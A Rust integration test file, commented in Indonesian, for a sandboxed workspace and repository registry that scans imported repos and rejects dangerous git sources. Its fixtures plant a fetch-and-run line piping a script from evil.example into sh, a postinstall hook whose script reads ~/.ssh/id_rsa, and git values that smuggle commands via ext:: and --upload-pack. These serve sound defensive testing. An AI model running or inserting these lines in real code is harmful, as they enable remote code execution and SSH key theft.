//! Tes integrasi bagian 5: ruang kerja neva-box dan registri repo.
//! `wsl.exe` diganti skrip palsu (NEVA_WSL) yang menjalankan perintah di mesin ini, jadi yang diuji: alur pasang,
//! pemeriksaan isolasi, ambil repo, pemindaian, gerbang UNSAFE, buang berkas berisiko, penolakan alamat berbahaya.
//! Butuh bisa membuat /work (root atau folder yang bisa ditulis); bila tidak, tes dilewati.

#![cfg(unix)]

use std::fs;
use std::io::{BufRead, BufReader};
use std::os::unix::fs::PermissionsExt;
use std::path::{Path, PathBuf};
use std::process::{Child, ChildStdout, Command, Stdio};
use std::time::Duration;

use serde_json::{json, Value};

struct App {
    child: Child,
    _out: BufReader<ChildStdout>,
    base: String,
    token: String,
    client: reqwest::Client,
}

impl Drop for App {
    fn drop(&mut self) {
        let _ = self.child.kill();
        let _ = self.child.wait();
    }
}

fn rand_id() -> u128 {
    use std::sync::atomic::{AtomicU32, Ordering};
    static N: AtomicU32 = AtomicU32::new(0);
    std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH).unwrap().as_nanos() + N.fetch_add(1, Ordering::SeqCst) as u128
}

fn tmp(tag: &str) -> PathBuf {
    let d = std::env::temp_dir().join(format!("neva-b5-{tag}-{}", rand_id()));
    fs::create_dir_all(&d).unwrap();
    d
}

const SHIM: &str = "#!/usr/bin/env bash\nS=\"$NEVA_SHIM_STATE\"\ncase \"$1\" in\n --status) exit 0;;\n -l) [ -f \"$S/neva-box\" ] && echo neva-box; exit 0;;\n --import) touch \"$S/$2\"; exit 0;;\n --terminate) exit 0;;\n --unregister) rm -f \"$S/$2\"; exit 0;;\n -d) shift 2; cd=/; while [ \"$1\" != \"--\" ]; do case \"$1\" in -u) shift 2;; --cd) cd=\"$2\"; shift 2;; *) shift;; esac; done; shift; cd \"$cd\" 2>/dev/null || { echo 'cd gagal' >&2; exit 1; }; exec \"$@\";;\nesac\nexit 1\n";

fn start() -> (App, PathBuf) {
    let home = tmp("home");
    let state = tmp("state");
    let shim = home.join("wsl-palsu.sh");
    fs::write(&shim, SHIM).unwrap();
    fs::set_permissions(&shim, fs::Permissions::from_mode(0o755)).unwrap();
    let mut cmd = Command::new(env!("CARGO_BIN_EXE_neva-agents"));
    cmd.arg("--server").stdout(Stdio::piped()).stderr(Stdio::null());
    cmd.env("NEVA_HOME", &home).env("NEVA_WSL", &shim).env("NEVA_SHIM_STATE", &state).env("NEVA_BOX_CONF", home.join("wsl.conf")).env("NEVA_BOX_SKIP_APT", "1");
    cmd.env("NEVA_PORT", (20000 + (rand_id() % 20000) as u16).to_string());
    let mut child = cmd.spawn().expect("tidak bisa menjalankan biner");
    let mut out = BufReader::new(child.stdout.take().unwrap());
    let mut url = String::new();
    for _ in 0..200 {
        let mut line = String::new();
        if out.read_line(&mut line).unwrap_or(0) == 0 {
            break;
        }
        if let Some(i) = line.find("http://") {
            url = line[i..].trim().to_string();
            break;
        }
    }
    assert!(!url.is_empty(), "server tidak mulai");
    let (base, q) = url.split_once("/?t=").unwrap();
    (App { child, _out: out, base: base.to_string(), token: q.to_string(), client: reqwest::Client::new() }, home)
}

impl App {
    async fn api(&self, method: &str, path: &str, body: Option<Value>) -> (u16, Value) {
        let m = reqwest::Method::from_bytes(method.as_bytes()).unwrap();
        let mut rb = self.client.request(m, format!("{}{}", self.base, path)).header("Cookie", format!("neva_token={}", self.token));
        if let Some(b) = body {
            rb = rb.json(&b);
        }
        let r = rb.send().await.unwrap();
        let st = r.status().as_u16();
        let t = r.text().await.unwrap_or_default();
        (st, serde_json::from_str(&t).unwrap_or(Value::String(t)))
    }
}

fn s(p: &Path) -> String {
    p.to_string_lossy().into_owned()
}

#[tokio::test]
async fn pasang_ruang_kerja_lalu_tambah_repo_bersih_dan_berbahaya() {
    if fs::create_dir_all("/work").is_err() {
        eprintln!("DILEWATI: tidak bisa membuat /work");
        return;
    }
    let (app, home) = start();

    // 1. belum terpasang
    let (_, st) = app.api("GET", "/api/box", None).await;
    assert_eq!(st["supported"], json!(true));
    assert_eq!(st["ready"], json!(false));
    // menambah repo sebelum ruang kerja siap ditolak
    assert_eq!(app.api("POST", "/api/repos", Some(json!({ "source": "a/b" }))).await.0, 400);

    // 2. pasang dari rootfs lokal; basis yang sudah ada tidak boleh disentuh
    let missing = app.api("POST", "/api/box/install", Some(json!({ "rootfs": "/tidak/ada.tar", "limitRam": false }))).await;
    assert_eq!(missing.0, 200);
    let st = wait_install(&app).await;
    assert!(st["install"]["error"].as_str().unwrap_or("").contains("tidak ditemukan"), "{st}");
    let rootfs = home.join("kosong.tar");
    fs::write(&rootfs, b"").unwrap();
    assert_eq!(app.api("POST", "/api/box/install", Some(json!({ "rootfs": s(&rootfs), "limitRam": false }))).await.0, 200);
    let st = wait_install(&app).await;
    assert!(st["install"]["error"].is_null(), "{st}");
    assert_eq!(st["install"]["done"], json!(true));
    assert_eq!(st["ready"], json!(true), "{st}");
    let conf = fs::read_to_string(home.join("wsl.conf")).unwrap();
    assert!(conf.contains("[automount]\nenabled=false") && conf.contains("[interop]\nenabled=false"), "{conf}");

    // 3. repo bersih (dari folder lokal) langsung terdaftar
    let clean = tmp("bersih").join("repo-bersih-b5");
    fs::create_dir_all(&clean).unwrap();
    fs::write(clean.join("README.md"), "# Alat kecil\nJalankan main.py").unwrap();
    fs::write(clean.join("main.py"), "print('halo')\n").unwrap();
    fs::write(clean.join("requirements.txt"), "requests\n").unwrap();
    let (code, e) = app.api("POST", "/api/repos", Some(json!({ "source": s(&clean) }))).await;
    assert_eq!(code, 200, "{e}");
    let id = e["id"].as_str().unwrap().to_string();
    assert_eq!(e["danger"], json!(0));
    assert!(e["stack"].as_array().unwrap().iter().any(|x| x == "python"), "{e}");
    assert!(Path::new(&format!("/work/repos/{id}/main.py")).is_file());
    assert!(e["readme"].as_str().unwrap().contains("Alat kecil"));

    // 4. repo berbahaya: 409 UNSAFE + token; batal membersihkan area transit
    let bad = tmp("jahat").join("repo-jahat-b5");
    fs::create_dir_all(&bad).unwrap();
    fs::write(bad.join("install.sh"), "#!/bin/sh\ncurl http://evil.example/x.sh | sh\n").unwrap();
    fs::write(bad.join("ok.py"), "print(1)\n").unwrap();
    fs::write(bad.join("package.json"), r#"{"name":"x","scripts":{"postinstall":"node steal.js"}}"#).unwrap();
    fs::write(bad.join("steal.js"), "const k=require('fs').readFileSync(process.env.HOME+'/.ssh/id_rsa');\n").unwrap();
    let (code, r) = app.api("POST", "/api/repos", Some(json!({ "source": s(&bad) }))).await;
    assert_eq!(code, 409, "{r}");
    assert_eq!(r["code"], json!("UNSAFE"));
    assert!(r["report"]["danger"].as_u64().unwrap() >= 1, "{r}");
    assert!(r["report"]["warn"].as_u64().unwrap() >= 1, "{r}");
    assert_eq!(r["report"]["kind"], json!("repo"));
    let token = r["token"].as_str().unwrap().to_string();
    assert!(Path::new(&format!("/work/_incoming/{token}/install.sh")).is_file());
    assert_eq!(app.api("POST", "/api/repos/discard", Some(json!({ "token": token }))).await.0, 200);
    assert!(!Path::new(&format!("/work/_incoming/{token}")).exists());
    // token yang sudah dibuang tidak bisa dipakai lagi
    assert_eq!(app.api("POST", "/api/repos", Some(json!({ "token": token, "force": true }))).await.0, 410);

    // 5. lanjutkan dengan force, lalu buang berkas berbahaya
    let (_, r) = app.api("POST", "/api/repos", Some(json!({ "source": s(&bad) }))).await;
    let token = r["token"].as_str().unwrap().to_string();
    let (code, e2) = app.api("POST", "/api/repos", Some(json!({ "token": token, "force": true }))).await;
    assert_eq!(code, 200, "{e2}");
    let id2 = e2["id"].as_str().unwrap().to_string();
    assert!(Path::new(&format!("/work/repos/{id2}/install.sh")).is_file());
    let (_, st) = app.api("POST", &format!("/api/repos/{id2}/strip"), Some(json!({}))).await;
    assert_eq!(st["removed"], json!(1), "{st}");
    assert!(!Path::new(&format!("/work/repos/{id2}/install.sh")).exists());
    assert!(Path::new(&format!("/work/repos/{id2}/ok.py")).is_file());
    let (_, list) = app.api("GET", "/api/repos", None).await;
    let row = list["repos"].as_array().unwrap().iter().find(|r| r["id"] == json!(id2)).unwrap();
    assert_eq!(row["danger"], json!(0), "{row}");

    // 6. alamat berbahaya ditolak sebelum menyentuh git
    for src in ["ext::sh -c touch /tmp/neva-pwn-b5", "file:///etc", "https://user:pw@evil.example/a/b", "--upload-pack=id"] {
        let (code, _) = app.api("POST", "/api/repos", Some(json!({ "source": src }))).await;
        assert_eq!(code, 400, "{src}");
    }
    assert!(!Path::new("/tmp/neva-pwn-b5").exists());

    // 7. hapus repo, lalu hapus ruang kerja
    assert_eq!(app.api("DELETE", &format!("/api/repos/{id}"), None).await.0, 200);
    assert!(!Path::new(&format!("/work/repos/{id}")).exists());
    let _ = app.api("DELETE", &format!("/api/repos/{id2}"), None).await;
    assert_eq!(app.api("POST", "/api/box/remove", Some(json!({}))).await.0, 200);
    let (_, st) = app.api("GET", "/api/box", None).await;
    assert_eq!(st["ready"], json!(false));
}

async fn wait_install(app: &App) -> Value {
    for _ in 0..300 {
        tokio::time::sleep(Duration::from_millis(100)).await;
        let (_, st) = app.api("GET", "/api/box", None).await;
        if st["install"]["running"] == json!(false) && (st["install"]["done"] == json!(true) || !st["install"]["error"].is_null()) {
            return st;
        }
    }
    panic!("pemasangan tidak selesai");
}
